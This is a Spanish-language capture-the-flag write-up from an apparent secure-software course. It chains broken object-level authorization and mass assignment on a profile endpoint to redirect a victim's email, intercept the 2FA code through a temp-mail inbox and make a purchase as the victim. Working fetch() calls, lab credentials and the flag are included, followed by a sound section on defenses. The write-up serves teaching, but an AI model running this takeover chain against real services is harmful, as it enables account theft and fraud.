# Challenge — ECommerce (BOLA + Asignación Masiva → secuestro del 2FA)

## Consigna

A **Juan** le metieron un crack que resultó ser un **info-stealer**, y su contraseña del e-commerce se filtró a la dark web. Ya tenemos la clave (`e1930b4927e6b6d9`), pero el login tiene **2FA por email**: el código OTP se manda a la casilla registrada de Juan, a la que no tenemos acceso.

El objetivo es **lograr que Juan compre "Memoria RAM 16GB DDR4"**. Entramos a la aplicación como usuario legítimo con la cuenta de **María** (`maria` / `120c7c1bba3421`).

---

## Lo que me dieron

- Sitio: `https://chl-9807fd18-...-ecommerce.softwareseguro.com.ar/`
- Credenciales de atacante (legítimas): `maria` / `120c7c1bba3421` (id de usuario `2`, sin 2FA).
- Credenciales de la víctima: `juan` / `e1930b4927e6b6d9` (id `1`, **con 2FA por email**). La clave la tenemos por la filtración; lo que **no** tenemos es la casilla donde le llega el código.
- Un panel de e-commerce con listado de productos, perfil de usuario y carrito/compras.

Logueado como `maria`, `GET /profile/` devuelve el perfil de la sesión:

```json
{ "username": "maria", "email": "maria@hacklab.com", "first_name": "María", "last_name": "Torres", "id": 2 }
```

Endpoints que mapeé:

| Método | Ruta | Uso |
|--------|------|-----|
| POST | `/login/` | Usuario + clave. Devuelve `{success, unique_id, user_id}` y **dispara el OTP por mail** |
| POST | `/verify-2fa/` | `{u, code}` → valida el OTP y activa la sesión del usuario del paso anterior |
| GET | `/profile/` | Perfil de la sesión actual |
| PUT | `/profile/` | **Actualiza el perfil (vulnerable)** |
| GET | `/productos/` | Lista de productos con su `id` |
| GET | `/compras/` | Compras del usuario de la sesión |
| POST | `/comprar/` | `{id_producto, id_usuario}` → registra una compra |

---

## ¿Qué son BOLA y Asignación Masiva?

Son dos fallas de la API que, combinadas, permiten tomar la cuenta.

**BOLA — Broken Object Level Authorization (OWASP API1).** El endpoint recibe un identificador (un `id`, un GUID, un parámetro de la URL…) y lo usa para buscar el objeto, **pero no verifica que el usuario autenticado tenga permiso sobre ese id**. Resultado: cualquiera con una sesión válida puede leer o modificar recursos de cualquier otro. El patrón vulnerable típico:

```python
# El id sale del body del cliente, no de la sesión -> cualquiera edita a cualquiera
def put_profile(request):
    data = json.loads(request.body)
    user = User.objects.get(id=data["id"])     # <-- confía en data["id"], no en request.user
    ...
```

**Asignación Masiva — Mass Assignment (OWASP API6).** El backend liga **todos** los campos del body al modelo, incluidos los que la UI nunca muestra ni deja editar (el dueño, el rol, el email, flags de admin…). Alcanza con mandar el campo extra en el JSON para pisarlo.

Acá el `PUT /profile/` sufre las dos: toma el `id` del **body** para decidir qué fila escribir (BOLA) y acepta el campo `email` del body sin que sea el de la UI (Mass Assignment). Y el `email` es justamente **el canal por el que viaja el OTP del 2FA**. Juntando los dos defectos: desde la cuenta de María puedo **cambiarle el email a Juan por uno mío**, disparar su login con la clave filtrada, y recibir yo el código.

---

## Resolución

### 1. Secuestrar el email de Juan (desde la sesión de María)

La clave del ataque: en vez de apuntar el email de Juan a una casilla sin acceso, lo apunto a un **mail descartable de temp-mail** (`tigaw99450@knyda.com`), una bandeja que se abre en el navegador y me deja **leer el OTP** directamente.

Disparo el `PUT` desde la **Console** del navegador, en la misma sesión ya logueada como María (así reusa la cookie y el token CSRF):

```js
const csrf = (document.cookie.match(/csrftoken=([^;]+)/) || [])[1] || '';
await fetch('/profile/', {
  method: 'PUT',
  headers: { 'Content-Type': 'application/json', 'X-CSRFToken': csrf },
  body: JSON.stringify({
    id: 1,                            // <-- id de Juan (BOLA: no es mi id de sesión)
    email: 'tigaw99450@knyda.com',    // <-- casilla descartable mía (Mass Assignment)
    first_name: 'Juan',
    last_name: 'Perez'
  })
});
// -> 200 {}
```

Detalles aprendidos sobre la marcha:

- Si **falta** `first_name` → `400 {"error":"Falta el campo first_name"}`. Hay que mandar los campos requeridos.
- Si se incluye `username` → `500 {"error":"No se puede cambiar el username."}`. Es el único campo blindado; hay que omitirlo.
- **Comprobación de que escribió la fila de Juan y no la mía:** `GET /profile/` desde la sesión de María sigue devolviendo `maria@hacklab.com`. El cambio de email se aplicó a la cuenta de Juan (id 1), no a la de la sesión.

### 2. Disparar el OTP hacia mi casilla

Con el email de Juan ya apuntando a mi temp-mail, logueo como Juan con la clave filtrada:

```js
await fetch('/login/', {
  method: 'POST',
  headers: { 'Content-Type': 'application/json', 'X-CSRFToken': csrf },
  body: JSON.stringify({ username: 'juan', password: 'e1930b4927e6b6d9' })
});
// -> 200 {"success": true, "unique_id": "ca641e60-c501-46d1-a642-41e7f62eec76", "user_id": 1}
```

El OTP llega a `tigaw99450@knyda.com`. Abro la bandeja del temp-mail y leo el código: **`4688`**.

### 3. Completar el 2FA (reemplaza la sesión de María por la de Juan)

El `unique_id` que devolvió el login es el que ata el OTP a esta sesión. Lo mando junto al código:

```js
await fetch('/verify-2fa/', {
  method: 'POST',
  headers: { 'Content-Type': 'application/json', 'X-CSRFToken': csrf },
  body: JSON.stringify({ u: 'ca641e60-c501-46d1-a642-41e7f62eec76', code: '4688' })
});
// -> 200 {"success": true}
```

Verifico que ya soy Juan: `GET /profile/` ahora responde

```json
{ "username": "juan", "email": "tigaw99450@knyda.com", "first_name": "Juan", "last_name": "Perez", "id": 1 }
```

### 4. Comprar la Memoria RAM como Juan

Busco el id del producto y disparo la compra:

```js
const prods = await fetch('/productos/').then(r => r.json());
const ram = prods.find(p => p.nombre.includes('Memoria RAM 16GB'));  // id = 5, $80.00
await fetch('/comprar/', {
  method: 'POST',
  headers: { 'Content-Type': 'application/json', 'X-CSRFToken': csrf },
  body: JSON.stringify({ id_producto: ram.id, id_usuario: 1 })
});
// -> 200 {"success": true}
```

### Resultado

Verificación final en `GET /compras/`:

```json
[
  { "nombre": "Procesador Intel Core i7", "id_producto": 4, "id_usuario": 1, "username": "juan", ... },
  { "nombre": "Memoria RAM 16GB DDR4",    "id_producto": 5, "id_usuario": 1, "username": "juan",
    "email": "tigaw99450@knyda.com", "precio": "80.00" }
]
```

- **Juan compró la Memoria RAM 16GB DDR4** (id 5, $80.00), sin que él haya hecho nada.
- **Flag:** `fe01348e4bf437fe03688896f7889107`
- Desafío superado ✅

---

## Lo que deja el ejercicio

Un cambio de email que parece inocuo se convierte en un **secuestro de cuenta completo**: el 2FA queda inútil porque el segundo factor se desvía a la casilla del atacante. La causa raíz está en el `PUT /profile/`, que confía en dos cosas del cliente que nunca debería: **qué fila editar** (el `id` del body) y **qué campos** aceptar (el `email`).

La defensa real:

- **Autorización por objeto (contra BOLA):** derivar el id del dueño **siempre** de la sesión/token (`request.user.id`), nunca del body ni de la URL. Si por diseño viene del cliente, comparar y rechazar con un 403 genérico si no coincide.
- **Lista blanca de campos (contra Mass Assignment):** usar un DTO/serializer que exponga sólo `first_name` y `last_name`. Todo lo demás del body se descarta. `email` no se edita por este camino.
- **El email es un factor verificado:** cualquier cambio de email debe requerir confirmación por link **al mail anterior** (doble opt-in) e **invalidar los OTP y sesiones en curso** hasta reconfirmar. Así un atacante no puede desviar el OTP cambiando el email en caliente.
- **2FA fuera de banda:** idealmente TOTP o WebAuthn en vez de email, para que el segundo factor no viaje por un canal cuya dirección es mutable desde la misma app.
- **Logs y alertas** de cambios de email y de logins desde IP nuevas inmediatamente después de un cambio de contacto.

Es el mismo principio que venimos viendo: **no confiar en el input del cliente para decisiones de autorización o de estado.** En el IDOR/Mass Assignment de los labs anteriores el servidor confiaba en el ID o en los campos que le mandaban; acá confía en ambos a la vez, y encima sobre el canal que sostiene el 2FA.
